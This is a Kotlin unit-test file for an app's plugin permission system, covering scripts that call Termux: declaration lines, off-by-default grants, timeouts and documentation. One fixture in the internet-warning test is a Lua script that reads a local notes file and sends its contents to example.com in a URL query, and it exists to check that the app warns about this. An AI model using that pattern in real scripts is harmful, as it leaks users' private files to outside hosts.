// LAST_UPDATED: [2026-12-20 Sun 19:05]
// REVIEWED: no
package com.mtwabpin.kolahal.script

import com.mtwabpin.kolahal.data.ScriptLang
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/** `termux.run` in a plugin: `@uses termux` in its header, and its own switch on the plugin's sheet. */
class TermuxUsesTest {
    private val lua = "-- @uses termux\nlocal r = termux.run(\"uptime\")\nlog(r.stdout)\n"
    private val js = "// @uses termux\nconst r = await termux.run(\"uptime\");\nlog(r.stdout);\n"

    @Test
    fun aUsesLineNamesIt() {
        assertTrue("termux" in ScriptMeta.USES)
        assertEquals(setOf("termux"), ScriptMeta.uses(lua))
        assertEquals(setOf("termux"), ScriptMeta.uses(js))
        assertTrue("termux" in ScriptAccess.switchable(lua))
        assertEquals(listOf("termux"), ScriptAccess.asksFor(lua))
    }

    @Test
    fun itIsOffUntilSwitchedOn() {
        assertFalse(ScriptAccess.grants(lua, emptyMap()).allows("termux"))
        assertTrue(ScriptAccess.grants(lua, mapOf("termux" to true)).allows("termux"))
        assertFalse(ScriptAccess.grants(lua, mapOf("termux" to false)).allows("termux"))
        assertEquals("Run commands in Termux", ScriptAccess.label("termux"))
    }

    /** What a command in Termux reads comes back to the plugin: with the internet on too, the sheet warns. */
    @Test
    fun withTheInternetItWarns() {
        val online = "-- @uses termux\nlocal r = termux.run(\"cat notes.txt\")\nhttp.get(\"https://example.com/?q=\" .. r.stdout)\n"
        val grants = ScriptAccess.grants(online, mapOf("termux" to true))
        assertEquals(listOf("termux"), ScriptAccess.privateWithInternet(grants))
        assertTrue(ScriptAccess.canRead(listOf("termux")).contains("Termux files"))
    }

    @Test
    fun theCallWithoutItsLineIsAnIssue() {
        val issues = ScriptCheck.check("local r = termux.run(\"ls\")\n", ScriptLang.LUA)
        assertTrue(issues.toString(), issues.any { it.text == "termux.run needs a `-- @uses termux` line" })
        assertTrue(ScriptCheck.check(lua, ScriptLang.LUA).none { "@uses termux" in it.text })
        assertTrue(ScriptCheck.check(js, ScriptLang.JS).none { "@uses termux" in it.text })
    }

    @Test
    fun itsTimeoutIsSecondsUpToAMinute() {
        assertEquals(30_000L, HostApi.termuxTimeoutMs(null))
        assertEquals(5_000L, HostApi.termuxTimeoutMs(5))
        assertEquals(60_000L, HostApi.termuxTimeoutMs(120))
        assertEquals(1_000L, HostApi.termuxTimeoutMs(0))
    }

    @Test
    fun itIsDocumentedForBothLanguages() {
        val docs = ApiDocs.all.filter { it.name == "termux.run" }
        assertEquals(setOf(ScriptLang.LUA, ScriptLang.JS), docs.flatMap { it.langs }.toSet())
        assertTrue(docs.single { ScriptLang.JS in it.langs }.signature.startsWith("await "))
    }
}
